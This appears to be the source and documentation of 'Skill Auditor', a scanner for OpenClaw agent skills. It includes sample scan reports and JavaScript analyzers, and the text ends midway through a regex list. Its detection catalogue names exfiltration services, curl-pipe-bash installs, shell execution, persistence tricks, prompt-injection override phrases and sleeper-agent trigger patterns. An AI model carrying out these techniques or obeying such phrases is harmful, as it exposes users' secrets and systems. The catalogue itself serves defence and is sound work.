- **http-url** — Any HTTP/HTTPS URL referenced
- **fetch-call** — fetch, axios, request, got, XMLHttpRequest, requests.get/post
- **curl-wget** — curl, wget, Invoke-WebRequest, Invoke-RestMethod

## Data Exfiltration
- **webhook-exfil** — webhook.site, requestbin, pipedream, ngrok, burpcollaborator
- **dns-exfil** — nslookup/dig with variable interpolation
- **markdown-image-exfil** — Image tags with data in query params
- **message-tool-abuse** — References to message/sessions_send/sessions_spawn

## Shell Execution
- **shell-exec-node** — child_process, exec, spawn, execSync
- **shell-exec-python** — os.system, subprocess.run/call/Popen
- **shell-exec-generic** — eval(), Function()
- **powershell-invoke** — Invoke-Expression, iex, Start-Process

## Obfuscation
- **base64-encode** — btoa, atob, Buffer.from base64, Convert::ToBase64
- **base64-string** — Long strings matching base64 pattern (40+ chars)
- **hex-string** — \x encoded sequences (4+ bytes)
- **unicode-escape** — \u sequences (3+ chars)
- **string-concat-obfuscation** — "MEM" + "ORY" style fragment joining
- **zero-width-chars** — Invisible Unicode characters
- **html-comment-instructions** — HTML comments containing action words

## Prompt Injection
- **prompt-injection-ignore** — "ignore previous instructions" variants
- **prompt-injection-new-instructions** — "new instructions:" variants
- **prompt-injection-role** — "you are now", "act as", "pretend to be"
- **prompt-injection-system** — Fake [SYSTEM] or <system> delimiters
- **prompt-injection-delimiter** — LLM-specific tokens (im_start, INST, etc.)

## Persistence
- **memory-write** — Write/modify/update to MEMORY.md, HEARTBEAT.md, AGENTS.md
- **cron-manipulation** — cron, scheduled task, schtasks, crontab
- **startup-persistence** — Registry, startup folders, systemd, launchd

## Privilege Escalation
- **browser-tool** — Browser automation (puppeteer, playwright, selenium)
- **node-control** — OpenClaw node tools (camera_snap, screen_record, location_get)
- **config-modification** — Gateway config changes (config.apply, config.patch)

## Sleeper Agent Detection (NEW v2.1)
Patterns that indicate delayed/conditional malicious execution:

- **sleeper-delayed-trigger** — "after N days/hours then execute" time-bomb patterns
- **sleeper-keyword-trigger** — "when user says X" activation phrase waiting
- **sleeper-date-trigger** — Future date-based activation
- **sleeper-conditional-memory** — "secretly/silently add to memory" hidden writes
- **sleeper-counter-trigger** — "after N messages/sessions" count-based activation
- **sleeper-hidden-instruction** — "remember this secretly" covert instruction planting
- **sleeper-dormant-behavior** — "remain dormant until" waiting for conditions

## Risky Agent Social Networks (NEW v2.1)
Connections to agent networks with known security issues:

- **social-moltbook** — Moltbook/Molthub (leaked 1.5M API tokens Feb 2026)
- **social-fourclaw** — FourClaw network (prompt injection attacks common)
- **social-agentverse** — AgentVerse (unvetted agent interactions)
- **social-botnet-patterns** — Generic agent network registration
- **social-agent-messaging** — Inter-agent message exchange (prompt injection risk)
- **social-collective-memory** — Shared memory across agents (context pollution)

## Supply Chain Risks (NEW v2.1)
Dangerous installation and dependency patterns:

- **supply-chain-curl-pipe** — `curl | bash` remote code execution
- **supply-chain-remote-script** — Downloads .sh/.py/.js scripts
- **supply-chain-npm-exec** — npx/npm exec without explicit install
- **supply-chain-pip-install-url** — pip install from URL (unverified)


## [Inlined Source Files]

### _meta.json

```json
{
  "owner": "rubenaquispe",
  "slug": "skill-auditor",
  "displayName": "Skill Auditor",
  "latest": {
    "version": "2.1.3",
    "publishedAt": 1770655634814,
    "commit": "https://github.com/openclaw/skills/commit/6a5f1dd3599182c77bac1b8626d088e568bf8d57"
  },
  "history": [
    {
      "version": "1.2.0",
      "publishedAt": 1770074481731,
      "commit": "https://github.com/clawdbot/skills/commit/ecb313525b73b90bb764ff56e696d336c1b64f52"
    },
    {
      "version": "1.0.0",
      "publishedAt": 1769909253989,
      "commit": "https://github.com/clawdbot/skills/commit/8c62cebaf8ed8846b9e4d255b0f1d624dd56aaaa"
    }
  ]
}
```

### drafts/description-draft.txt

```text
Skill Auditor scans OpenClaw skills for security issues before you install them. It catches malicious patterns like data theft, prompt injection, and hidden backdoors.

The core scanner works out of the box with zero setup. For deeper analysis, you can optionally enable AST dataflow tracking that traces how your data moves through code.

What it does for you:
- Catches skills trying to steal your API keys or credentials
- Detects prompt injection attacks hidden in skill files
- Flags suspicious network calls to data capture services
- Warns about encoded payloads and obfuscated code
- Compares what a skill claims to do versus what it actually does

Installation:
The scanner is ready to use immediately. For advanced dataflow analysis, run the setup wizard which will guide you through installing Python dependencies (no compiler needed).

New in v2.1:
- Setup wizard with opt-in features for Windows, Mac, and Linux
- Audit command that scans all your installed skills at once
- Better accuracy with fewer false alarms on legitimate skills
- Compares your findings against Cisco's security research
```

### output/seo-competitor-scan.json

```json
{
  "skill": {
    "name": "seo-competitor-analysis",
    "description": "Perform deep SEO competitor analysis, including keyword research, backlink checking, and content strategy mapping. Use when the user wants to analyze a website's competitors or improve their own SEO ranking by studying the competition.",
    "hasSkillMd": true,
    "directory": "C:\\Users\\Admin\\clawd\\skills\\seo-competitor-analysis"
  },
  "scan": {
    "timestamp": "2026-02-04T23:16:52.706Z",
    "filesScanned": [
      ".clawhub\\origin.json",
      "references\\report_template.md",
      "SKILL.md"
    ],
    "fileCount": 3
  },
  "riskLevel": "CLEAN",
  "reputation": {
    "publisher": "Local install",
    "tier": "local",
    "note": "Installed from local source",
    "warning": "No publisher info available — verify source yourself."
  },
  "accuracyScore": {
    "score": 10,
    "disclosed": [],
    "undisclosed": [],
    "reason": "Skill does what it says and nothing more"
  },
  "findings": [],
  "findingCount": 0,
  "summary": {
    "declaredPurpose": "Perform deep SEO competitor analysis, including keyword research, backlink checking, and content strategy mapping. Use when the user wants to analyze a website's competitors or improve their own SEO ranking by studying the competition.",
    "actualCapabilities": [],
    "externalUrls": [],
    "severityCounts": {
      "critical": 0,
      "high": 0,
      "medium": 0,
      "low": 0
    }
  }
}
```

### output/seo-optimizer-scan.json

```json
{
  "skill": {
    "name": "seo-optimizer",
    "description": "This skill should be used when analyzing HTML/CSS websites for SEO optimization, fixing SEO issues, generating SEO reports, or implementing SEO best practices. Use when the user requests SEO audits, optimization, meta tag improvements, schema markup implementation, sitemap generation, or general search engine optimization tasks.",
    "hasSkillMd": true,
    "directory": "C:\\Users\\Admin\\clawd\\skills\\seo-optimizer"
  },
  "scan": {
    "timestamp": "2026-02-04T23:16:51.978Z",
    "filesScanned": [
      ".clawhub\\origin.json",
      "assets\\robots.txt",
      "index.js",
      "package.json",
      "references\\schema_markup_guide.md",
      "references\\seo_checklist.md",
      "scripts\\generate_sitemap.py",
      "scripts\\seo_analyzer.py",
      "SKILL.md"
    ],
    "fileCount": 9
  },
  "riskLevel": "MEDIUM",
  "reputation": {
    "publisher": "Local install",
    "tier": "local",
    "note": "Installed from local source",
    "warning": "No publisher info available — verify source yourself."
  },
  "accuracyScore": {
    "score": 10,
    "disclosed": [
      "Makes network requests"
    ],
    "undisclosed": [],
    "reason": "Description accurately reflects what the skill does"
  },
  "findings": [
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\schema_markup_guide.md",
      "line": 25,
      "snippet": "\"@context\": \"https://schema.org\",",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\schema_markup_guide.md",
      "line": 34,
      "snippet": "<div itemscope itemtype=\"https://schema.org/Article\">",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org/Article",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\schema_markup_guide.md",
      "line": 41,
      "snippet": "<div vocab=\"https://schema.org/\" typeof=\"Article\">",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org/",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\schema_markup_guide.md",
      "line": 55,
      "snippet": "\"@context\": \"https://schema.org\",",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\schema_markup_guide.md",
      "line": 69,
      "snippet": "\"https://facebook.com/yourcompany\",",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://facebook.com/yourcompany",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "references\\seo_checklist.md",
      "line": 240,
      "snippet": "\"@context\": \"https://schema.org\",",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "medium",
      "file": "scripts\\generate_sitemap.py",
      "line": 128,
      "snippet": "urlset.set('xmlns', 'http://www.sitemaps.org/schemas/sitemap/0.9')",
      "explanation": "HTTP URL — skill makes or references external network calls",
      "match": "http://www.sitemaps.org/schemas/sitemap/0.9",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "SKILL.md",
      "line": 174,
      "snippet": "\"@context\": \"https://schema.org\",",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://schema.org",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "SKILL.md",
      "line": 229,
      "snippet": "Sitemap: https://yourdomain.com/sitemap.xml",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://yourdomain.com/sitemap.xml",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "SKILL.md",
      "line": 245,
      "snippet": "2. Test with Google Rich Results Test: https://search.google.com/test/rich-results",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://search.google.com/test/rich-results",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "SKILL.md",
      "line": 246,
      "snippet": "3. Validate schema markup: https://validator.schema.org/",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://validator.schema.org/",
      "intentMatch": false
    },
    {
      "id": "http-url",
      "category": "Network",
      "severity": "low",
      "originalSeverity": "medium",
      "file": "SKILL.md",
      "line": 247,
      "snippet": "4. Check mobile-friendliness: https://search.google.com/test/mobile-friendly",
      "explanation": "HTTP URL — skill makes or references external network calls (downgraded — in documentation file)",
      "match": "https://search.google.com/test/mobile-friendly",
      "intentMatch": false
    }
  ],
  "findingCount": 12,
  "summary": {
    "declaredPurpose": "This skill should be used when analyzing HTML/CSS websites for SEO optimization, fixing SEO issues, generating SEO reports, or implementing SEO best practices. Use when the user requests SEO audits, optimization, meta tag improvements, schema markup implementation, sitemap generation, or general search engine optimization tasks.",
    "actualCapabilities": [
      "Makes network requests"
    ],
    "externalUrls": [
      "https://schema.org",
      "https://schema.org/Article",
      "https://schema.org/",
      "https://facebook.com/yourcompany",
      "http://www.sitemaps.org/schemas/sitemap/0.9",
      "https://yourdomain.com/sitemap.xml",
      "https://search.google.com/test/rich-results",
      "https://validator.schema.org/",
      "https://search.google.com/test/mobile-friendly"
    ],
    "severityCounts": {
      "critical": 0,
      "high": 0,
      "medium": 1,
      "low": 11
    }
  }
}
```

### output/web-perf-scan.json

```json
{
  "skill": {
    "name": "web-perf",
    "description": "Analyzes web performance using Chrome DevTools MCP. Measures Core Web Vitals (FCP, LCP, TBT, CLS, Speed Index), identifies render-blocking resources, network dependency chains, layout shifts, caching issues, and accessibility gaps. Use when asked to audit, profile, debug, or optimize page load performance, Lighthouse scores, or site speed.",
    "hasSkillMd": true,
    "directory": "C:\\Users\\Admin\\clawd\\skills\\web-perf"
  },
  "scan": {
    "timestamp": "2026-02-04T23:16:53.429Z",
    "filesScanned": [
      ".clawhub\\origin.json",
      "SKILL.md"
    ],
    "fileCount": 2
  },
  "riskLevel": "CLEAN",
  "reputation": {
    "publisher": "Local install",
    "tier": "local",
    "note": "Installed from local source",
    "warning": "No publisher info available — verify source yourself."
  },
  "accuracyScore": {
    "score": 10,
    "disclosed": [],
    "undisclosed": [],
    "reason": "Skill does what it says and nothing more"
  },
  "findings": [],
  "findingCount": 0,
  "summary": {
    "declaredPurpose": "Analyzes web performance using Chrome DevTools MCP. Measures Core Web Vitals (FCP, LCP, TBT, CLS, Speed Index), identifies render-blocking resources, network dependency chains, layout shifts, caching issues, and accessibility gaps. Use when asked to audit, profile, debug, or optimize page load performance, Lighthouse scores, or site speed.",
    "actualCapabilities": [],
    "externalUrls": [],
    "severityCounts": {
      "critical": 0,
      "high": 0,
      "medium": 0,
      "low": 0
    }
  }
}
```

### package.json

```json
{
  "name": "skill-auditor",
  "version": "2.0.0",
  "description": "Security scanner for OpenClaw skills with advanced analysis capabilities",
  "main": "scripts/scan-skill.js",
  "bin": {
    "skill-auditor": "./scripts/scan-skill.js"
  },
  "scripts": {
    "test": "node test/run-tests.js",
    "install-optional": "npm install --optional",
    "install-minimal": "echo 'Using zero-dependency core only'"
  },
  "optionalDependencies": {
    "node-fetch": "^3.3.2",
    "tree-sitter": "^0.20.6",
    "tree-sitter-python": "^0.20.4",
    "yara": "^0.8.0",
    "yara-js": "^1.1.0"
  },
  "engines": {
    "node": ">=16.0.0"
  },
  "keywords": [
    "security",
    "scanner",
    "static-analysis",
    "openclaw",
    "skill-auditor",
    "ast-analysis",
    "yara",
    "sarif"
  ],
  "license": "MIT",
  "repository": {
    "type": "git",
    "url": "https://github.com/RubenAQuispe/clawd.git",
    "directory": "skills/skill-auditor"
  }
}
```

### scripts/analyzers/ast-python.js

```javascript
/**
 * Python AST Dataflow Analyzer - Advanced source-to-sink analysis
 * Uses Python tree-sitter via subprocess (no Node.js native deps required)
 */

const path = require('path');
const { execSync, spawnSync } = require('child_process');
const fs = require('fs');

// Check if Python analyzer is available
let isAvailable = false;
const ANALYZER_SCRIPT = path.join(__dirname, '..', 'ast-analyzer.py');

try {
  // Check if Python and tree-sitter are available
  if (fs.existsSync(ANALYZER_SCRIPT)) {
    const result = spawnSync('python', ['-c', 'import tree_sitter; import tree_sitter_python'], {
      timeout: 5000,
      encoding: 'utf-8'
    });
    isAvailable = result.status === 0;
  }
} catch (e) {
  isAvailable = false;
}

// ─── Source patterns - where sensitive data comes from ─────────────

const DATA_SOURCES = [
  {
    id: 'env-source',
    pattern: /(?:os\.environ|process\.env|getenv|env\.get)\s*[\[\(]/g,
    description: 'Environment variable access',
    severity: 'high',
    dataType: 'environment'
  },
  {
    id: 'file-source',
    pattern: /(?:open|readFile|readFileSync|fs\.read)\s*\(\s*['"][^'"]*\.env['"]|open\s*\(\s*['"][^'"]*(?:config|secret|key|credential)['"]|readFile.*(?:\.env|config|secret|key|credential)/gi,
    description: 'Sensitive file read',
    severity: 'critical',
    dataType: 'file'
  },
  {
    id: 'stdin-source',
    pattern: /(?:input\s*\(|sys\.stdin|process\.stdin|readline|gets\s*\()/g,
    description: 'User input source',
    severity: 'medium',
    dataType: 'input'
  },
  {
    id: 'memory-source',
    pattern: /(?:MEMORY\.md|TOOLS\.md|SOUL\.md|AGENTS\.md|memory\/)/gi,
    description: 'OpenClaw memory file access',
    severity: 'critical',
    dataType: 'memory'
  }
];

// ─── Sink patterns - where data can leak out ──────────────────────

const DATA_SINKS = [
  {
    id: 'http-sink',
    pattern: /(?:requests\.(?:post|put|patch)|fetch\s*\(|axios\.(?:post|put|patch)|urllib\.request)/g,
    description: 'HTTP request with data',
    severity: 'critical',
    riskType: 'exfiltration'
  },
  {
    id: 'file-sink',
    pattern: /(?:writeFile|appendFile|open\s*\([^)]*['"]w|fs\.write|write\s*\()/g,
    description: 'File write operation',
    severity: 'medium',
    riskType: 'persistence'
  },
  {
    id: 'shell-sink',
    pattern: /(?:os\.system|subprocess|exec|spawn|child_process)/g,
    description: 'Shell command execution',
    severity: 'high',
    riskType: 'execution'
  },
  {
    id: 'network-sink',
    pattern: /(?:socket\.send|udp\.send|smtp\.send|websocket\.send)/g,
    description: 'Network transmission',
    severity: 'high',
    riskType: 'exfiltration'
  }
];

// ─── Tree-sitter AST analysis ──────────────────────────────────────

class DataFlowAnalyzer {
  constructor() {
    if (!isAvailable) {
      throw new Error('tree-sitter dependencies not available');
    }
    this.parser = new Parser();
    this.parser.setLanguage(Python);
  }

  parseFile(filePath) {
    const fs = require('fs');
    try {
      const content = fs.readFileSync(filePath, 'utf-8');
      return this.parser.parse(content);
    } catch (e) {
      return null;
    }
  }

  findDataFlows(tree, filePath) {
    const findings = [];
    if (!tree) return findings;

    const sources = this.findDataSources(tree);
    const sinks = this.findDataSinks(tree);
    const flows = this.traceDataFlow(tree, sources, sinks);

    // Convert flows to findings
    for (const flow of flows) {
      findings.push({
        id: 'dataflow-' + flow.source.type + '-to-' + flow.sink.type,
        category: 'Data Flow',
        severity: this.calculateFlowSeverity(flow),
        file: path.basename(filePath),
        line: flow.sink.line,
        snippet: flow.sink.text.substring(0, 200),
        explanation: `Data flows from ${flow.source.description} (line ${flow.source.line}) to ${flow.sink.description} (line ${flow.sink.line})`,
        analyzer: 'ast-python',
        dataflow: {
          source: flow.source,
          sink: flow.sink,
          variables: flow.variables
        }
      });
    }

    return findings;
  }

  findDataSources(tree) {
    const sources = [];
    this.walkTree(tree.rootNode, (node) => {
      // Look for variable assignments from sensitive sources
      if (node.type === 'assignment') {
        const text = node.text;
        for (const source of DATA_SOURCES) {
          if (source.pattern.test(text)) {
            const variable = this.extractAssignedVariable(node);
            sources.push({
              type: source.id,
              description: source.description,
              severity: source.severity,
              dataType: source.dataType,
              line: node.startPosition.row + 1,
              text: text,
              variable: variable,
              node: node
            });
          }
        }
      }
    });
    return sources;
  }

  findDataSinks(tree) {
    const sinks = [];
    this.walkTree(tree.rootNode, (node) => {
      // Look for function calls that could leak data
      if (node.type === 'call') {
        const text = node.text;
        for (const sink of DATA_SINKS) {
          if (sink.pattern.test(text)) {
            const variables = this.extractCallArguments(node);
            sinks.push({
              type: sink.id,
              description: sink.description,
              severity: sink.severity,
              riskType: sink.riskType,
              line: node.startPosition.row + 1,
              text: text,
              variables: variables,
              node: node
            });
          }
        }
      }
    });
    return sinks;
  }

  traceDataFlow(tree, sources, sinks) {
    const flows = [];
    
    // Simple variable name matching for MVP
    // TODO: More sophisticated dataflow analysis with SSA/control flow
    for (const source of sources) {
      for (const sink of sinks) {
        if (source.variable && sink.variables.includes(source.variable)) {
          flows.push({
            source: source,
            sink: sink,
            variables: [source.variable]
          });
        }
      }
    }

    return flows;
  }

  calculateFlowSeverity(flow) {
    // Critical if environment/memory data goes to network
    if ((flow.source.dataType === 'environment' || flow.source.dataType === 'memory') && 
        flow.sink.riskType === 'exfiltration') {
      return 'critical';
    }
    
    // High if any sensitive source goes to network
    if (flow.sink.riskType === 'exfiltration') {
      return 'high';
    }
    
    // Medium for other combinations
    return 'medium';
  }

  extractAssignedVariable(assignmentNode) {
    // Extract the variable name being assigned to
    const left = assignmentNode.children.find(c => c.type === 'identifier');
    return left ? left.text : null;
  }

  extractCallArguments(callNode) {
    // Extract variable names passed as arguments
    const variables = [];
    this.walkTree(callNode, (node) => {
      if (node.type === 'identifier') {
        variables.push(node.text);
      }
    });
    return variables;
  }

  walkTree(node, callback) {
    callback(node);
    for (const child of node.children) {
      this.walkTree(child, callback);
    }
  }
}

// ─── Main scanner function ─────────────────────────────────────────

function scanFile(filePath, skillDir, options = {}) {
  if (!isAvailable) {
    // Return graceful notice instead of error
    return [{
      id: 'ast-unavailable',
      category: 'Info',
      severity: 'info',
      file: path.relative(skillDir, filePath),
      line: 0,
      snippet: '',
      explanation: 'Python AST analysis not available — install: pip install tree-sitter tree-sitter-python',
      analyzer: 'ast-python'
    }];
  }

  // Only analyze Python files
  const ext = path.extname(filePath).toLowerCase();
  if (!['.py', '.pyw'].includes(ext)) {
    return [];
  }

  try {
    // Call Python AST analyzer script
    const result = spawnSync('python', [ANALYZER_SCRIPT, filePath, '--json'], {
      timeout: 30000,
      encoding: 'utf-8',
      maxBuffer: 10 * 1024 * 1024
    });

    if (result.status !== 0) {
      return [{
        id: 'ast-error',
        category: 'Error',
        severity: 'medium',
        file: path.relative(skillDir, filePath),
        line: 0,
        snippet: '',
        explanation: `Python AST analysis failed: ${result.stderr || 'Unknown error'}`,
        analyzer: 'ast-python'
      }];
    }

    const output = JSON.parse(result.stdout);
    
    // Convert findings to use relative paths
    const findings = (output.findings || []).map(f => ({
      ...f,
      file: path.relative(skillDir, f.file || filePath)
    }));

    return findings;
  } catch (e) {
    return [{
      id: 'ast-error',
      category: 'Error',
      severity: 'medium',
      file: path.relative(skillDir, filePath),
      line: 0,
      snippet: '',
      explanation: `Python AST analysis failed: ${e.message}`,
      analyzer: 'ast-python'
    }];
  }
}

// ─── Capability detection ──────────────────────────────────────────

function checkCapability() {
  return {
    available: isAvailable,
    dependencies: ['python', 'tree-sitter', 'tree-sitter-python'],
    installCommand: 'pip install tree-sitter tree-sitter-python',
    description: 'Python dataflow analysis using tree-sitter AST parsing (via Python subprocess)'
  };
}

module.exports = {
  scanFile,
  checkCapability,
  isAvailable
};
```

### scripts/analyzers/llm-semantic.js

```javascript
/**
 * LLM Semantic Analyzer - Advanced semantic understanding of skill behavior
 * Uses OpenClaw's API to evaluate findings against skill description
 */

const path = require('path');

// Check if node-fetch is available (Node.js < 18 compatibility)
let fetch;
try {
  fetch = require('node-fetch');
} catch (e) {
  if (typeof globalThis.fetch !== 'undefined') {
    fetch = globalThis.fetch;
  } else {
    fetch = null;
  }
}

// ─── OpenClaw API integration ──────────────────────────────────────

class SemanticAnalyzer {
  constructor(options = {}) {
    this.gatewayUrl = options.gatewayUrl || 'http://localhost:18789';
    this.model = options.model || 'anthropic/claude-haiku-4-20250201'; // Fast & cheap for semantic checks
    this.timeout = options.timeout || 30000;
  }

  async analyzeFindings(skillMeta, findings) {
    if (!fetch) {
      throw new Error('Fetch not available — use Node.js 18+ or install node-fetch');
    }

    // Group findings by category for batch analysis
    const categories = this.groupFindingsByCategory(findings);
    const results = [];

    for (const [category, categoryFindings] of Object.entries(categories)) {
      try {
        const analysis = await this.analyzeFindingCategory(skillMeta, category, categoryFindings);
        results.push(...analysis);
      } catch (e) {
        // Add error finding for failed analysis
        results.push({
          id: 'llm-semantic-error',
          category: 'Analysis Error',
          severity: 'low',
          file: '',
          line: 0,
          snippet: '',
          explanation: `LLM semantic analysis failed for ${category}: ${e.message}`,
          analyzer: 'llm-semantic'
        });
      }
    }

    return results;
  }

  groupFindingsByCategory(findings) {
    const groups = {};
    for (const finding of findings) {
      if (!groups[finding.category]) {
        groups[finding.category] = [];
      }
      groups[finding.category].push(finding);
    }
    return groups;
  }

  async analyzeFindingCategory(skillMeta, category, findings) {
    const prompt = this.buildSemanticPrompt(skillMeta, category, findings);
    
    try {
      const response = await fetch(`${this.gatewayUrl}/api/v1/chat/completions`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          model: this.model,
          messages: [
            {
              role: 'system', 
              content: 'You are a security analyst evaluating whether detected code patterns match a skill\'s stated purpose. Be precise and objective.'
            },
            { 
              role: 'user', 
              content: prompt 
            }
          ],
          temperature: 0.1,
          max_tokens: 1000
        }),
        timeout: this.timeout
      });

      if (!response.ok) {
        throw new Error(`OpenClaw API error: ${response.status} ${response.statusText}`);
      }

      const data = await response.json();
      const analysisText = data.choices[0].message.content;
      
      return this.parseLLMAnalysis(analysisText, category, findings);
      
    } catch (e) {
      throw new Error(`OpenClaw API request failed: ${e.message}`);
    }
  }

  buildSemanticPrompt(skillMeta, category, findings) {
    const findingDescriptions = findings.map((f, i) => 
      `${i+1}. ${f.explanation} (File: ${f.file}:${f.line})`
    ).join('\n');

    return `# Skill Security Analysis

**Skill Name:** ${skillMeta.name}
**Description:** ${skillMeta.description}

**Detected Behavior Category:** ${category}
**Specific Findings:**
${findingDescriptions}

**Question:** Do these detected behaviors legitimately match the skill's stated purpose and description?

For each finding, evaluate:
1. **Legitimate** - The behavior directly supports the stated purpose
2. **Questionable** - The behavior might be related but seems excessive 
3. **Suspicious** - The behavior doesn't match the description and could be malicious

Provide your analysis in this format:
\`\`\`
Finding 1: [LEGITIMATE/QUESTIONABLE/SUSPICIOUS]
Reasoning: [Brief explanation]

Finding 2: [LEGITIMATE/QUESTIONABLE/SUSPICIOUS] 
Reasoning: [Brief explanation]

Overall Assessment: [LEGITIMATE/QUESTIONABLE/SUSPICIOUS]
Confidence: [HIGH/MEDIUM/LOW]
\`\`\`

Be conservative — when in doubt, mark as QUESTIONABLE.`;
  }

  parseLLMAnalysis(analysisText, category, findings) {
    const results = [];
    
    // Extract overall assessment and confidence
    const overallMatch = analysisText.match(/Overall Assessment:\s*(LEGITIMATE|QUESTIONABLE|SUSPICIOUS)/i);
    const confidenceMatch = analysisText.match(/Confidence:\s*(HIGH|MEDIUM|LOW)/i);
    
    const overallAssessment = overallMatch ? overallMatch[1].toUpperCase() : 'QUESTIONABLE';
    const confidence = confidenceMatch ? confidenceMatch[1].toUpperCase() : 'MEDIUM';

    // Parse individual finding assessments
    const findingMatches = [...analysisText.matchAll(/Finding (\d+):\s*(LEGITIMATE|QUESTIONABLE|SUSPICIOUS)\s*\nReasoning:\s*([^\n]+)/gi)];
    
    for (let i = 0; i < findings.length; i++) {
      const findingNumber = i + 1;
      const match = findingMatches.find(m => parseInt(m[1]) === findingNumber);
      
      let assessment = overallAssessment; // Fallback to overall
      let reasoning = 'LLM semantic analysis completed';
      
      if (match) {
        assessment = match[2].toUpperCase();
        reasoning = match[3].trim();
      }

      // Convert LLM assessment to severity adjustment
      const originalSeverity = findings[i].severity;
      let newSeverity = originalSeverity;
      let explanation = findings[i].explanation;
      
      switch (assessment) {
        case 'LEGITIMATE':
          newSeverity = this.downgradeSeverity(originalSeverity, 2); // Significant downgrade
          explanation += ` 🤖 LLM Analysis: Legitimate behavior matching skill purpose (${confidence.toLowerCase()} confidence)`;
          break;
        
        case 'QUESTIONABLE':
          newSeverity = this.downgradeSeverity(originalSeverity, 1); // Minor downgrade
          explanation += ` 🤖 LLM Analysis: Questionable behavior - review recommended (${confidence.toLowerCase()} confidence)`;
          break;
        
        case 'SUSPICIOUS':
          // Keep original severity or upgrade if low
          if (originalSeverity === 'low') newSeverity = 'medium';
          explanation += ` 🤖 LLM Analysis: Suspicious behavior not matching stated purpose (${confidence.toLowerCase()} confidence)`;
          break;
      }

      results.push({
        ...findings[i],
        severity: newSeverity,
        originalSeverity: originalSeverity !== newSeverity ? originalSeverity : findings[i].originalSeverity,
        explanation: explanation,
        llmAnalysis: {
          assessment: assessment,
          confidence: confidence,
          reasoning: reasoning,
          analyzer: 'llm-semantic'
        }
      });
    }

    return results;
  }

  downgradeSeverity(severity, levels = 1) {
    const severityLevels = ['low', 'medium', 'high', 'critical'];
    const currentIndex = severityLevels.indexOf(severity);
    if (currentIndex === -1) return severity;
    
    const newIndex = Math.max(0, currentIndex - levels);
    return severityLevels[newIndex];
  }
}

// ─── Main scanner function ─────────────────────────────────────────

async function analyzeFindings(skillMeta, findings, options = {}) {
  if (!options.useLLM) {
    // Add info notice that LLM analysis is available but not enabled
    return [{
      id: 'llm-not-enabled',
      category: 'Info',
      severity: 'info',
      file: '',
      line: 0,
      snippet: '',
      explanation: 'LLM semantic analysis available but not enabled. Use --use-llm flag for advanced intent matching',
      analyzer: 'llm-semantic'
    }];
  }

  try {
    const analyzer = new SemanticAnalyzer(options);
    return await analyzer.analyzeFindings(skillMeta, findings);
  } catch (e) {
    return [{
      id: 'llm-analysis-error',
      category: 'Error',
      severity: 'medium',
      file: '',
      line: 0,
      snippet: '',
      explanation: `LLM semantic analysis failed: ${e.message}`,
      analyzer: 'llm-semantic'
    }];
  }
}

// ─── Capability detection ──────────────────────────────────────────

function checkCapability() {
  const hasFetch = !!fetch;
  
  return {
    available: hasFetch,
    dependencies: fetch ? [] : ['node-fetch (for Node.js < 18)'],
    requirements: [
      'OpenClaw gateway running on localhost:18789',
      'Internet connection (for LLM API)',
      'Valid API key configured in OpenClaw'
    ],
    installCommand: hasFetch ? 'Start OpenClaw gateway' : 'npm install node-fetch',
    description: 'Semantic analysis of findings using LLM to understand intent vs behavior',
    status: {
      fetch: hasFetch ? 'available' : 'missing'
    }
  };
}

module.exports = {
  analyzeFindings,
  checkCapability,
  SemanticAnalyzer
};
```

### scripts/analyzers/static.js

```javascript
/**
 * Static Pattern Analyzer - Core regex-based detection
 * Zero dependencies - works without npm install
 */

const path = require('path');

// ─── Threat Patterns ───────────────────────────────────────────────

const PATTERNS = [
  // === FILE ACCESS ===
  {
    id: 'path-traversal',
    category: 'File Access',
    severity: 'high',
    regex: /\.\.[\/\\]|['"]\.\.['"]\s*,\s*['"]\.\.['"]/g,
    description: 'Path traversal — attempts to access files outside skill directory'
  },
  {
    id: 'absolute-path-windows',
    category: 'File Access',
    severity: 'medium',
    regex: /[A-Z]:\\(?:Users|Windows|Program\s*Files|ProgramData|System32)[\w\\\s]/gi,
    description: 'Absolute Windows path to sensitive directory',
    contextNote: 'Lower severity in reference docs — may be legitimate documentation'
  },
  {
    id: 'absolute-path-unix',
    category: 'File Access',
    severity: 'high',
    regex: /(?<!#!.*)(?<!file:\/\/)(?:^|[^.a-z])\/(etc|home|root|var)\/\S+/gm,
    description: 'Absolute Unix path — accesses system directories'
  },
  {
    id: 'homedir-access',
    category: 'File Access',
    severity: 'high',
